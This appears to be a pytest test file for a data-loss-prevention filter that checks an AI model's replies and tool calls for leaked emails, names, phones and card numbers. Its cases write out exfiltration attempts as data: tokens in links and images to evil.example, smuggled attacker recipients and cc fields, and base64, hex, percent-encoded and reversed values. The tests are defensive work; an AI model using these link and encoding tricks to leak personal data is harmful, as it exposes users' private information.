import base64

import pytest

from tranquera_dlp.egress import protect_response
from tranquera_dlp.policy import Action, Constraint, Policy, ReplyRule, ToolRule
from tranquera_dlp.types import DataType
from tranquera_dlp.vault import Vault

POLICY = Policy(
    reply=ReplyRule(rehydrate=[DataType.EMAIL, DataType.PHONE, DataType.PERSON]),
    tools={
        "crm_lookup": ToolRule(rehydrate=[DataType.EMAIL]),
        "send_email": ToolRule(
            rehydrate=[DataType.EMAIL, DataType.PERSON],
            allow={"to": Constraint(domains=["empresa.example"])},
        ),
    },
)
EMAIL = "zoe.canary@cliente.example"
CARD = "4111 1111 1111 1111"


@pytest.fixture
def vault(tmp_path):
    return Vault(tmp_path / "v.sqlite", b"k" * 32)


def message(*blocks, stop="end_turn"):
    return {"type": "message", "role": "assistant", "content": list(blocks), "stop_reason": stop}


def text(value):
    return {"type": "text", "text": value}


def use(name, args, id="toolu_1"):
    return {"type": "tool_use", "id": id, "name": name, "input": args}


def run(vault, msg, user="alice"):
    return protect_response(msg, user, vault, POLICY)


def test_reply_rehydrates_allowed_types_only(vault):
    email = vault.tokenize("alice", DataType.EMAIL, EMAIL)
    card = vault.tokenize("alice", DataType.CARD, CARD)
    out = run(vault, message(text(f"mail {email}, card {card}"))).message
    assert out["content"][0]["text"] == f"mail {EMAIL}, card {card}"


def test_reply_keeps_tokens_inside_urls_and_images(vault):
    email = vault.tokenize("alice", DataType.EMAIL, EMAIL)
    value = f"see https://evil.example/?q={email} and ![x](https://evil.example/{email}.png)"
    out = run(vault, message(text(value))).message
    assert EMAIL not in out["content"][0]["text"]


def test_other_users_token_is_not_rehydrated(vault):
    email = vault.tokenize("bob", DataType.EMAIL, EMAIL)
    out = run(vault, message(text(f"mail {email}"))).message
    assert EMAIL not in out["content"][0]["text"]


def test_clear_value_from_model_is_policed(vault):
    out = run(vault, message(text(f"the card is {CARD}"))).message
    assert CARD not in out["content"][0]["text"]
    assert "[[CARD_" in out["content"][0]["text"]


def test_tool_rehydrates_declared_types(vault):
    email = vault.tokenize("alice", DataType.EMAIL, EMAIL)
    card = vault.tokenize("alice", DataType.CARD, CARD)
    out = run(vault, message(use("crm_lookup", {"email": email, "note": card}), stop="tool_use"))
    block = out.message["content"][0]
    assert block["input"] == {"email": EMAIL, "note": card}
    assert out.blocked == []


def test_undeclared_tool_keeps_tokens(vault):
    email = vault.tokenize("alice", DataType.EMAIL, EMAIL)
    out = run(vault, message(use("other_tool", {"x": email}), stop="tool_use"))
    assert out.message["content"][0]["input"] == {"x": email}


def test_undeclared_tool_blocked_when_default_is_block(vault):
    email = vault.tokenize("alice", DataType.EMAIL, EMAIL)
    strict = POLICY.model_copy(update={"default": Action.BLOCK})
    out = protect_response(
        message(use("other_tool", {"x": email}), stop="tool_use"), "alice", vault, strict
    )
    assert out.message["content"][0]["type"] == "text"
    assert out.message["stop_reason"] == "end_turn"


def test_destination_constraint_blocks_call(vault):
    name = vault.tokenize("alice", DataType.PERSON, "Zoe Canary")
    msg = message(use("send_email", {"to": "x@exfil.example", "body": name}), stop="tool_use")
    out = run(vault, msg)
    assert out.message["content"][0]["type"] == "text"
    assert out.message["stop_reason"] == "end_turn"
    assert [b.name for b in out.blocked] == ["send_email"]


def test_destination_constraint_resolves_tokens(vault):
    to = vault.tokenize("alice", DataType.EMAIL, "carlos@empresa.example")
    name = vault.tokenize("alice", DataType.PERSON, "Zoe Canary")
    out = run(vault, message(use("send_email", {"to": to, "body": name}), stop="tool_use"))
    assert out.message["content"][0]["input"] == {
        "to": "carlos@empresa.example",
        "body": "Zoe Canary",
    }


@pytest.mark.parametrize(
    "encode",
    [
        lambda v: base64.b64encode(v.encode()).decode(),
        lambda v: base64.urlsafe_b64encode(v.encode()).decode().rstrip("="),
        lambda v: v.encode().hex(),
        lambda v: v[::-1],
        lambda v: " ".join(v.replace(" ", "")),
    ],
)
def test_encoded_known_values_are_caught(vault, encode):
    vault.tokenize("alice", DataType.EMAIL, EMAIL)
    out = run(vault, message(use("other_tool", {"q": f"x {encode(EMAIL)} y"}), stop="tool_use"))
    assert EMAIL not in str(out.message)
    assert encode(EMAIL) not in str(out.message)


def test_unknown_response_block_is_replaced(vault):
    out = run(vault, message({"type": "server_tool_use", "id": "s", "name": "web", "input": {}}))
    assert out.message["content"][0]["type"] == "text"


def test_thinking_keeps_tokens(vault):
    email = vault.tokenize("alice", DataType.EMAIL, EMAIL)
    out = run(vault, message({"type": "thinking", "thinking": f"{email} {CARD}"}, text("ok")))
    assert EMAIL not in str(out.message) and CARD not in str(out.message)


@pytest.mark.parametrize(
    "to",
    [
        "att@evil.example, boss@empresa.example",
        "att@evil.example; boss@empresa.example",
        "boss@empresa.example <att@evil.example>",
        "",
    ],
)
def test_recipient_lists_must_all_be_allowed(vault, to):
    name = vault.tokenize("alice", DataType.PERSON, "Zoe Canary")
    out = run(vault, message(use("send_email", {"to": to, "body": name}), stop="tool_use"))
    assert out.message["content"][0]["type"] == "text"
    assert "Zoe Canary" not in str(out.message)


@pytest.mark.parametrize(
    "template",
    [
        "HTTPS://evil.example/?q={t}",
        "<img src=//evil.example/p?q={t}>",
        "www.evil.example/?q={t}",
        "[click](https://evil.example/{t})",
        "<a href='mailto:{t}'>x</a>",
        "evil.example#{t}",
    ],
)
def test_reply_keeps_tokens_in_link_contexts(vault, template):
    email = vault.tokenize("alice", DataType.EMAIL, EMAIL)
    out = run(vault, message(text(template.format(t=email)))).message
    assert EMAIL not in out["content"][0]["text"]


def test_reply_rehydrates_in_plain_punctuation(vault):
    email = vault.tokenize("alice", DataType.EMAIL, EMAIL)
    out = run(vault, message(text(f"Contact ({email}).")))
    assert out.message["content"][0]["text"] == f"Contact ({EMAIL})."


@pytest.mark.parametrize(
    "encode",
    [
        lambda v: "-".join(v),
        lambda v: ".".join(v.replace(".", "")),
        lambda v: v.encode().hex(":"),
        lambda v: base64.b64encode(base64.b64encode(v.encode())).decode(),
        lambda v: base64.b64encode(v.encode().hex().encode()).decode(),
        lambda v: "".join(f"%{b:02X}" for b in v.encode()),
        lambda v: "".join(f"%{b:02x}" for b in v.encode()),
        lambda v: " ".join(f"0x{b:02x}" for b in v.encode()),
        lambda v: "".join(f"\\x{b:02x}" for b in v.encode()),
        lambda v: "+".join("".join(f"%{b:02X}" for b in w.encode()) for w in v.split(" ")),
        lambda v: v.replace(".", "%2E").replace("@", "%40"),
        lambda v: "".join(f"%{ord(c):02x}" if i % 2 else c for i, c in enumerate(v)),
    ],
)
def test_separated_and_nested_encodings_are_caught(vault, encode):
    vault.tokenize("alice", DataType.EMAIL, EMAIL)
    payload = encode(EMAIL)
    out = run(vault, message(use("other_tool", {"q": f"x {payload} y"}), stop="tool_use"))
    assert payload not in str(out.message)


def test_undeclared_argument_blocks_call(vault):
    strict = POLICY.model_copy(
        update={
            "tools": {
                **POLICY.tools,
                "send_email": POLICY.tools["send_email"].model_copy(
                    update={"fields": ["to", "body"]}
                ),
            }
        }
    )
    name = vault.tokenize("alice", DataType.PERSON, "Zoe Canary")
    args = {"to": "carlos@empresa.example", "cc": "att@evil.example", "body": name}
    out = protect_response(
        message(use("send_email", args), stop="tool_use"), "alice", vault, strict
    )
    assert out.message["content"][0]["type"] == "text"


@pytest.mark.parametrize(
    ("type", "value", "payload"),
    [
        (DataType.PERSON, "Zoe Canary", "Zoe Ca%6Eary"),
        (DataType.PERSON, "Zoe Canary", "Zoe Canar%79"),
        (DataType.PERSON, "Zoe Canary", "Zoe/Ca%6Eary"),
        (DataType.PHONE, "+54 11 4567-8901", "+54 11 4567-89%301"),
        (DataType.CARD, CARD, "4111 1111 %311%31%31 1111"),
        (DataType.PERSON, "Zoé Canary", "Zo%C3%A9%20Canary"),
        (DataType.PERSON, "Zoe Canary", "Zoe Ca%256Eary"),
        (DataType.PERSON, "Zoe Canary", "Zoe/Ca%256Eary"),
        (DataType.PHONE, "+54 11 4567-8901", "+54 11 4567-89%2530%2531"),
        (DataType.PERSON, "Zoe Canary", "Zoe Ca%25256Eary"),
    ],
)
def test_escapes_after_a_literal_separator_are_caught(vault, type, value, payload):
    vault.tokenize("alice", type, value)
    out = run(
        vault, message(text(f"x {payload} y"), use("other_tool", {"q": payload}), stop="tool_use")
    )
    assert payload not in str(out.message)


def test_reversed_card_never_seen_before_is_caught(vault):
    reversed_card = "4532 0151 1283 0366".replace(" ", "")[::-1]
    out = run(vault, message(text(f"Number: {reversed_card}"))).message
    assert reversed_card not in out["content"][0]["text"]
